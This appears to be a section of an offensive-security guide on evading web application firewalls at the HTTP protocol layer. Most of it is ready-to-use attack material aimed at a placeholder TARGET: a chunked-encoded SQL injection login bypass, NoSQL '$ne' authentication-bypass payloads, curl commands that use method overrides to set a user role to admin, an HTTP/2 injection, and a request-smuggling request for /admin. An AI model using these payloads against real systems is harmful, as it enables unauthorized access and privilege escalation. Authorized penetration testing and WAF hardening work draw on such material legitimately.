# HTTP-Protocol-Layer Bypass
## 2.1 Chunked Transfer Encoding

The WAF may not fully parse a chunked request:

```http
POST /api/login HTTP/1.1
Transfer-Encoding: chunked

3
pas
5
sword
1
=
5
admin
1
'
3
 OR
3
 '1
4
'='1
0

```

## 2.2 Content-Type switching

The WAF usually only inspects the body of specific Content-Types:

```bash
# JSON → URL encoding (if the backend accepts both)
Content-Type: application/x-www-form-urlencoded
password[$ne]=&username=admin

# URL encoding → JSON
Content-Type: application/json
{"password": {"$ne": ""}}

# Use a non-standard Content-Type
Content-Type: text/plain
Content-Type: application/xml
Content-Type: multipart/form-data
```

## 2.3 HTTP-method switching

```bash
# The WAF may only inspect GET/POST
# Try PUT/PATCH/DELETE/OPTIONS
curl -X PUT "http://TARGET/api/user" -d '{"role":"admin"}'

# Method override
curl -X POST "http://TARGET/api" -H "X-HTTP-Method-Override: PUT"
curl -X POST "http://TARGET/api" -H "X-Method-Override: DELETE"
```

## 2.4 Abusing HTTP/2 features

```bash
# HTTP/2 pseudo-headers may not be inspected by the WAF
# Use an h2c (HTTP/2 cleartext) upgrade
curl --http2 "http://TARGET/?id=1' OR '1'='1"

# HTTP/2 CRLF injection
# H2 allows \r\n inside header values
```

## 2.5 HTTP request smuggling

If the front end (WAF/CDN) and the backend parse HTTP inconsistently:

```http
POST / HTTP/1.1
Content-Length: 6
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
...
```
→ For detailed smuggling techniques, see the `cache-poisoning-smuggling` skill
